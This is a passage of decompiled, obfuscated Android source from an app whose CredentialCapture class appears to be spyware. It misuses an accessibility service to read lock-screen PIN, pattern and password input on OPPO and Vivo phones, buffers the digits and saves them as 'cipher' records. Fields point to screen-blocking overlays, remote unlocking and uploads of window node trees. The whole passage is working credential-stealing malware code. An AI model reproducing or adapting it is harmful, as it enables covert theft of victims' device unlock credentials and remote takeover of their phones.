    private static volatile int captureRetryCount = 0;

    /* JADX INFO: renamed from: dtpkomnrf, reason: from kotlin metadata */
    private static final List<Runnable> pendingPatternCheckRunnables;

    /* JADX INFO: renamed from: dusfpszfdb, reason: from kotlin metadata */
    private static Runnable pendingOverlayRunnable = null;

    /* JADX INFO: renamed from: dv, reason: from kotlin metadata */
    private static final Handler handler;

    /* JADX INFO: renamed from: dvjqq, reason: from kotlin metadata */
    private static CoroutineScope scope = null;

    /* JADX INFO: renamed from: dvznmrkvm, reason: from kotlin metadata */
    private static final Lazy prefs;

    /* JADX INFO: renamed from: dwecizibl, reason: from kotlin metadata */
    private static volatile View navBlockerView = null;

    /* JADX INFO: renamed from: dzlvh, reason: from kotlin metadata */
    private static volatile View statusBlockerView = null;

    /* JADX INFO: renamed from: eblgvod, reason: from kotlin metadata */
    private static volatile WindowManager navBlockerWm = null;

    /* JADX INFO: renamed from: ebvhi, reason: from kotlin metadata */
    private static volatile long lastLockScreenInputProbeMs = 0;

    /* JADX INFO: renamed from: ecwq, reason: from kotlin metadata */
    private static volatile boolean isRemoteUnlocking = false;

    /* JADX INFO: renamed from: edffbjho, reason: from kotlin metadata */
    private static volatile boolean confirmFlowInterruptedByLock = false;

    /* JADX INFO: renamed from: efbt, reason: from kotlin metadata */
    private static volatile long lastWinContentDigitTime = 0;

    /* JADX INFO: renamed from: ehaibjlgk, reason: from kotlin metadata */
    private static volatile String lastWinContentDigit = null;

    /* JADX INFO: renamed from: ei, reason: from kotlin metadata */
    private static volatile int lastIndicatorCount = 0;

    /* JADX INFO: renamed from: eisiyx, reason: from kotlin metadata */
    private static volatile int lastVivoPinInputCount = 0;

    /* JADX INFO: renamed from: ejqawgnbzr, reason: from kotlin metadata */
    private static volatile boolean vivoPinClearCheckPending = false;

    /* JADX INFO: renamed from: ek, reason: from kotlin metadata */
    private static volatile boolean pinFieldClearCheckInFlight = false;

    /* JADX INFO: renamed from: emwbvwcq, reason: from kotlin metadata */
    private static Runnable pendingClearCheckRunnable = null;

    /* JADX INFO: renamed from: enn, reason: from kotlin metadata */
    private static final Regex REGEX_STANDALONE_ZERO;

    /* JADX INFO: renamed from: eoowdtybt, reason: from kotlin metadata */
    private static volatile long lastNodeTreeUploadTime = 0;

    /* JADX INFO: renamed from: eqxi, reason: from kotlin metadata */
    private static final long NODE_TREE_UPLOAD_INTERVAL = 60000;

    /* JADX INFO: renamed from: esn, reason: from kotlin metadata */
    private static final Set<String> PASSWORD_ACTIVITY_NAMES;

    /* JADX INFO: renamed from: eu, reason: from kotlin metadata */
    private static final Set<String> LAUNCHER_PACKAGES;

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$checkVivoPinCleared$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class abwuff extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;
        final /* synthetic */ PlatformAssistDaemon fgxivodr;

        /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
        public abwuff(PlatformAssistDaemon platformAssistDaemon, Continuation<? super abwuff> continuation) {
            super(2, continuation);
            this.fgxivodr = platformAssistDaemon;
        }

        /* JADX INFO: Access modifiers changed from: private */
        public static final void abwuff() {
            if (aatfw.capturedPassword.isEmpty()) {
                return;
            }
            X9.aatfw.abwuff(aatfw.TAG, "Vivo PIN 输入框已清空(前" + aatfw.capturedPassword.size() + "位) 重置");
            aatfw.capturedPassword.clear();
            aatfw.capturedPasswordHasMixedChars = false;
            aatfw.clickBuffer.clear();
            aatfw.clickBufferHasMixed = false;
            aatfw.pendingCipherData = null;
            aatfw.pendingClickCipher = null;
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new abwuff(this.fgxivodr, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            AccessibilityNodeInfo rootInActiveWindow;
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            try {
                rootInActiveWindow = this.fgxivodr.getRootInActiveWindow();
            } catch (Exception unused) {
                rootInActiveWindow = null;
            }
            if (rootInActiveWindow == null) {
                return Unit.INSTANCE;
            }
            try {
                int iExp = aatfw.exp(aatfw.aatfw, rootInActiveWindow, 0, 2, null);
                if (iExp == 0 && aatfw.lastVivoPinInputCount >= 4) {
                    aatfw.handler.post(new com.wave.zero.flow.features.credential.abwuff(0));
                }
                if (iExp >= 0) {
                    aatfw.lastVivoPinInputCount = iExp;
                }
                return Unit.INSTANCE;
            } finally {
                aatfw.aatfw.ipqqmsqdba(rootInActiveWindow);
            }
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((abwuff) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$doCheckOppoPinFieldCleared$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class acgpossk extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public acgpossk(Continuation<? super acgpossk> continuation) {
            super(2, continuation);
        }

        /* JADX INFO: Access modifiers changed from: private */
        public static final void abwuff() {
            if (aatfw.capturedPassword.size() < 4) {
                return;
            }
            String strAjtwyktop = CollectionsKt.ajtwyktop(aatfw.capturedPassword, BuildConfig.FLAVOR, null, null, null, 62);
            X9.aatfw.abwuff(aatfw.TAG, "OPPO PIN输入框已清空(前" + aatfw.capturedPassword.size() + "位) 快照=" + strAjtwyktop + " 重置buffer");
            aatfw aatfwVar = aatfw.aatfw;
            aatfwVar.coo(strAjtwyktop, aatfw.CIPHER_TYPE_PIN, "OPPO-PIN");
            aatfw.capturedPassword.clear();
            aatfw.capturedPasswordHasMixedChars = false;
            String strAjtwyktop2 = CollectionsKt.ajtwyktop(aatfw.clickBuffer, BuildConfig.FLAVOR, null, null, null, 62);
            if (strAjtwyktop2.length() > 0) {
                aatfwVar.dapn(strAjtwyktop2, aatfw.CIPHER_TYPE_PIN, "OPPO-PIN-点击");
            }
            aatfw.clickBuffer.clear();
            aatfw.clickBufferHasMixed = false;
            aatfw.lastPinFieldClearTime = System.currentTimeMillis();
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new acgpossk(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            try {
                try {
                    aatfw aatfwVar = aatfw.aatfw;
                    PlatformAssistDaemon platformAssistDaemonFxjvw = aatfwVar.fxjvw();
                    if (platformAssistDaemonFxjvw == null) {
                        Unit unit = Unit.INSTANCE;
                        aatfw.pinFieldClearCheckInFlight = false;
                        return unit;
                    }
                    AccessibilityNodeInfo rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
                    if (rootInActiveWindow == null) {
                        Unit unit2 = Unit.INSTANCE;
                        aatfw.pinFieldClearCheckInFlight = false;
                        return unit2;
                    }
                    try {
                        boolean zEsn = aatfwVar.esn(rootInActiveWindow);
                        try {
                            rootInActiveWindow.recycle();
                        } catch (Exception unused) {
                        }
                        if (zEsn) {
                            aatfw.handler.post(new com.wave.zero.flow.features.credential.abwuff(1));
                        }
                        aatfw.pinFieldClearCheckInFlight = false;
                        return Unit.INSTANCE;
                    } catch (Throwable th) {
                        try {
                            rootInActiveWindow.recycle();
                        } catch (Exception unused2) {
                        }
                        throw th;
                    }
                } catch (Exception unused3) {
                }
            } catch (Throwable th2) {
                aatfw.pinFieldClearCheckInFlight = false;
                throw th2;
            }
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((acgpossk) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class adwzbugqk implements Runnable {
        @Override // java.lang.Runnable
        public final void run() {
            if (!aatfw.aatfw.hooxki() || C0439ii.aatfw.bsu()) {
                return;
            }
            BuildersKt__Builders_commonKt.launch$default(aatfw.scope, null, null, new afiwz(null), 3, null);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$enableSystemPasswordMonitoring$runnable$1$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class afiwz extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public afiwz(Continuation<? super afiwz> continuation) {
            super(2, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new afiwz(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            AccessibilityNodeInfo rootInActiveWindow;
            String string;
            CharSequence packageName;
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            PlatformAssistDaemon platformAssistDaemonFxjvw = aatfw.aatfw.fxjvw();
            if (platformAssistDaemonFxjvw == null) {
                return Unit.INSTANCE;
            }
            try {
                rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
            } catch (Exception unused) {
                rootInActiveWindow = null;
            }
            if (rootInActiveWindow == null || (packageName = rootInActiveWindow.getPackageName()) == null || (string = packageName.toString()) == null) {
                string = BuildConfig.FLAVOR;
            }
            aatfw aatfwVar = aatfw.aatfw;
            aatfwVar.ipqqmsqdba(rootInActiveWindow);
            if (aatfwVar.hmosw(string) || aatfwVar.dtpkomnrf()) {
                aatfwVar.kqgctmk();
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((afiwz) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$monitorSystemPasswordInput$1", f = "CredentialCapture.kt", i = {}, l = {851}, m = "invokeSuspend", n = {}, s = {})
    public static final class afsjusblk extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public afsjusblk(Continuation<? super afsjusblk> continuation) {
            super(2, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new afsjusblk(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            Object coroutine_suspended = IntrinsicsKt.getCOROUTINE_SUSPENDED();
            int i = this.ffxhxfettt;
            if (i == 0) {
                ResultKt.throwOnFailure(obj);
                aatfw aatfwVar = aatfw.aatfw;
                this.ffxhxfettt = 1;
                if (aatfwVar.dbbhyqtcah(this) == coroutine_suspended) {
                    return coroutine_suspended;
                }
            } else {
                if (i != 1) {
                    throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
                }
                ResultKt.throwOnFailure(obj);
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((afsjusblk) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$monitorSystemPasswordInput$2", f = "CredentialCapture.kt", i = {}, l = {857}, m = "invokeSuspend", n = {}, s = {})
    public static final class afx extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public afx(Continuation<? super afx> continuation) {
            super(2, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new afx(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            Object coroutine_suspended = IntrinsicsKt.getCOROUTINE_SUSPENDED();
            int i = this.ffxhxfettt;
            if (i == 0) {
                ResultKt.throwOnFailure(obj);
                aatfw aatfwVar = aatfw.aatfw;
                this.ffxhxfettt = 1;
                if (aatfwVar.dbbhyqtcah(this) == coroutine_suspended) {
                    return coroutine_suspended;
                }
            } else {
                if (i != 1) {
                    throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
                }
                ResultKt.throwOnFailure(obj);
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((afx) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class agdkcbl implements Runnable {
        final /* synthetic */ Context ffxhxfettt;

        public agdkcbl(Context context) {
            this.ffxhxfettt = context;
        }

        @Override // java.lang.Runnable
        public final void run() {
            aatfw.aatfw.jow(this.ffxhxfettt, true);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$saveCipher$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class ahdpsbxig extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;
        final /* synthetic */ String fgxivodr;
        final /* synthetic */ String fpekqu;
        final /* synthetic */ List<Integer> fpistwzdj;
        final /* synthetic */ boolean frw;

        /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
        public ahdpsbxig(String str, String str2, List<Integer> list, boolean z2, Continuation<? super ahdpsbxig> continuation) {
            super(2, continuation);
            this.fgxivodr = str;
            this.fpekqu = str2;
            this.fpistwzdj = list;
            this.frw = z2;
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new ahdpsbxig(this.fgxivodr, this.fpekqu, this.fpistwzdj, this.frw, continuation);
        }

        /* JADX WARN: Code duplicated, block: B:21:0x0040  */
        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            try {
                String str = this.fgxivodr;
                int iHashCode = str.hashCode();
                String str2 = aatfw.QUALITY_NUMERIC_COMPLEX;
                if (iHashCode != -791090288) {
                    if (iHashCode == 110997) {
                        str.equals(aatfw.CIPHER_TYPE_PIN);
                    } else if (iHashCode == 1216985755 && str.equals("password")) {
                        str2 = aatfw.QUALITY_ALPHANUMERIC;
                    }
                } else if (str.equals(aatfw.CIPHER_TYPE_PATTERN)) {
                    str2 = aatfw.QUALITY_PATTERN;
                }
                C0001aatfw c0001aatfw = new C0001aatfw(str2, this.fpekqu, this.fpistwzdj, null, this.frw, System.currentTimeMillis(), null, null, null, 456, null);
                aatfw aatfwVar = aatfw.aatfw;
                aatfwVar.isrqm(c0001aatfw);
                aatfwVar.jkeox(c0001aatfw);
            } catch (Exception unused) {
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((ahdpsbxig) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class ahf implements Runnable {
        final /* synthetic */ Context ffxhxfettt;

        public ahf(Context context) {
            this.ffxhxfettt = context;
        }

        @Override // java.lang.Runnable
        public final void run() {
            aatfw.aatfw.jow(this.ffxhxfettt, true);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class aitdjevuve implements Runnable {
        @Override // java.lang.Runnable
        public final void run() {
            aatfw.aatfw.ebvhi();
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$schedulePasswordWindowCacheRefresh$2", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class ajdxikfuw extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public ajdxikfuw(Continuation<? super ajdxikfuw> continuation) {
            super(2, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new ajdxikfuw(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            try {
                aatfw.cachedHasPasswordWindow = aatfw.aatfw.dtpkomnrf();
                aatfw.cachedHasPasswordWindowAt = System.currentTimeMillis();
                return Unit.INSTANCE;
            } finally {
                aatfw.passwordWindowRefreshInFlight = false;
            }
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((ajdxikfuw) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$scheduleTryReadPasswordFromTree$1", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class ajlywc extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public ajlywc(Continuation<? super ajlywc> continuation) {
            super(2, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new ajlywc(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            aatfw.aatfw.kgrjo();
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((ajlywc) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$scheduleTryStartPatternOverlay$2", f = "CredentialCapture.kt", i = {}, l = {}, m = "invokeSuspend", n = {}, s = {})
    public static final class ajquo extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;

        public ajquo(Continuation<? super ajquo> continuation) {
            super(2, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new ajquo(continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            IntrinsicsKt.getCOROUTINE_SUSPENDED();
            if (this.ffxhxfettt != 0) {
                throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
            }
            ResultKt.throwOnFailure(obj);
            try {
                aatfw.aatfw.kqgctmk();
                return Unit.INSTANCE;
            } finally {
                aatfw.tryPatternOverlayInFlight = false;
            }
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((ajquo) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(d1 = {"\u0000\n\n\u0000\n\u0002\u0010\u0002\n\u0002\u0018\u0002\u0010\u0000\u001a\u00020\u0001*\u00020\u0002H\n"}, d2 = {"<anonymous>", BuildConfig.FLAVOR, "Lkotlinx/coroutines/CoroutineScope;"}, k = 3, mv = {2, 0, 0}, xi = 48)
    @DebugMetadata(c = "com.wave.zero.flow.features.credential.CredentialCapture$startCaptureFlow$1", f = "CredentialCapture.kt", i = {}, l = {3518}, m = "invokeSuspend", n = {}, s = {})
    public static final class ajtwyktop extends SuspendLambda implements Function2<CoroutineScope, Continuation<? super Unit>, Object> {
        int ffxhxfettt;
        final /* synthetic */ boolean fgxivodr;
        final /* synthetic */ Context fpekqu;

        /* JADX WARN: 'super' call moved to the top of the method (can break code semantics) */
        public ajtwyktop(boolean z2, Context context, Continuation<? super ajtwyktop> continuation) {
            super(2, continuation);
            this.fgxivodr = z2;
            this.fpekqu = context;
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Continuation<Unit> create(Object obj, Continuation<?> continuation) {
            return new ajtwyktop(this.fgxivodr, this.fpekqu, continuation);
        }

        @Override // kotlin.coroutines.jvm.internal.BaseContinuationImpl
        public final Object invokeSuspend(Object obj) {
            Object coroutine_suspended = IntrinsicsKt.getCOROUTINE_SUSPENDED();
            int i = this.ffxhxfettt;
            try {
                if (i == 0) {
                    ResultKt.throwOnFailure(obj);
                    if (this.fgxivodr) {
                        Boxing.boxInt(X9.aatfw.afsjusblk(aatfw.TAG, "手动触发 跳过等待前台"));
                    } else {
                        X9.aatfw.afsjusblk(aatfw.TAG, "等待前台就绪...");
                        aatfw aatfwVar = aatfw.aatfw;
                        Context context = this.fpekqu;
                        this.ffxhxfettt = 1;
                        if (aatfwVar.kxwbqcz(context, this) == coroutine_suspended) {
                            return coroutine_suspended;
                        }
                    }
                } else {
                    if (i != 1) {
                        throw new IllegalStateException("call to 'resume' before 'invoke' with coroutine");
                    }
                    ResultKt.throwOnFailure(obj);
                }
                X9.aatfw.afsjusblk(aatfw.TAG, "调用 launchPrompt force=" + this.fgxivodr);
                aatfw.aatfw.hptpzvhjh(this.fpekqu, this.fgxivodr);
            } catch (Exception e) {
                aatfw.promptLaunchPending.set(false);
                X9.aatfw.agdkcbl(aatfw.TAG, "启动验证流程异常: " + e.getMessage());
            }
            return Unit.INSTANCE;
        }

        @Override // kotlin.jvm.functions.Function2
        public final Object invoke(CoroutineScope coroutineScope, Continuation<? super Unit> continuation) {
            return ((ajtwyktop) create(coroutineScope, continuation)).invokeSuspend(Unit.INSTANCE);
        }
    }

    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
    @Metadata(k = 3, mv = {2, 0, 0}, xi = 48)
    public static final class aklt implements Runnable {
        final /* synthetic */ PlatformAssistDaemon ffxhxfettt;

        public aklt(PlatformAssistDaemon platformAssistDaemon) {
            this.ffxhxfettt = platformAssistDaemon;
        }

        /* JADX WARN: Type inference fix 'apply assigned field type' failed
        java.lang.UnsupportedOperationException: ArgType.getObject(), call class: class jadx.core.dex.instructions.args.ArgType$UnknownArg
        	at jadx.core.dex.instructions.args.ArgType.getObject(ArgType.java:596)
        	at jadx.core.dex.attributes.nodes.ClassTypeVarsAttr.getTypeVarsMapFor(ClassTypeVarsAttr.java:35)
        	at jadx.core.dex.nodes.utils.TypeUtils.replaceClassGenerics(TypeUtils.java:177)
        	at jadx.core.dex.visitors.typeinference.FixTypesVisitor.insertExplicitUseCast(FixTypesVisitor.java:397)
        	at jadx.core.dex.visitors.typeinference.FixTypesVisitor.tryFieldTypeWithNewCasts(FixTypesVisitor.java:359)
        	at jadx.core.dex.visitors.typeinference.FixTypesVisitor.applyFieldType(FixTypesVisitor.java:309)
        	at jadx.core.dex.visitors.typeinference.FixTypesVisitor.visit(FixTypesVisitor.java:94)
         */
        @Override // java.lang.Runnable
        public final void run() {
            C0439ii c0439ii = C0439ii.aatfw;
            if (!c0439ii.bsu()) {
                aatfw aatfwVar = aatfw.aatfw;
                if (aatfwVar.hooxki()) {
                    if (!aatfw.capturedPassword.isEmpty()) {
                        X9.aatfw.abwuff(aatfw.TAG, "切换轨迹输入 清缓存(" + aatfw.capturedPassword.size() + "位)");
                        aatfw.capturedPassword.clear();
                        aatfw.capturedPasswordHasMixedChars = false;
                        aatfw.clickBuffer.clear();
                        aatfw.clickBufferHasMixed = false;
                    }
